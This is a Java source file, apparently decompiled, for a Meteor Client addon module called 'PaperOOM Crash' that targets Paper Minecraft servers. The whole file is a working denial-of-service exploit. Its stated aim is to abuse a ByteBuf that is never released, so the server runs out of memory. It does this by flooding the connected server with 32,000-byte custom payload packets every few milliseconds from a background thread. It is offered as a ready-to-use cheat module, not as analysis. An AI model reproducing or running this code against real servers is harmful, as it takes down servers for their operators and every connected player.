package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import com.x310.clarity.utils.payload.PaperCustomPayload;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_2817;
import net.minecraft.class_634;

public class PaperOOMCrash extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<Integer> interval;
   private Thread thread;
   private volatile boolean running;

   private void stopOomThread() {
      this.running = false;
      this.thread = null;
   }

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
         this.stopOomThread();
      }

   }

   public PaperOOMCrash() {
      super(Main.CRASH_GROUP, "PaperOOM Crash", "Abuses a flaw where a ByteBuf is not properly released to cause OutOfMemoryError");
      this.sg = this.settings.createGroup("Paper OOM");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.interval = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Delay")).description("Milliseconds between packets.")).defaultValue(2)).min(2).max(10).sliderMax(10).build());
      this.running = false;
   }

   public void onActivate() {
      this.running = true;
      this.thread = new Thread(() -> {
         if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
            class_634 handler = this.mc.method_1562();
            class_2817 packet = new class_2817(new PaperCustomPayload(new byte[32000]));

            while(this.running) {
               try {
                  handler.method_52787(packet);
                  Thread.sleep((long)(Integer)this.interval.get());
               } catch (Exception e) {
                  e.printStackTrace();
               }
            }

         }
      });
      this.thread.setName("PaperOOMCrash-Thread");
      this.thread.setDaemon(true);
      this.thread.start();
   }

   public void onDeactivate() {
      this.running = false;
      this.thread = null;
   }
}
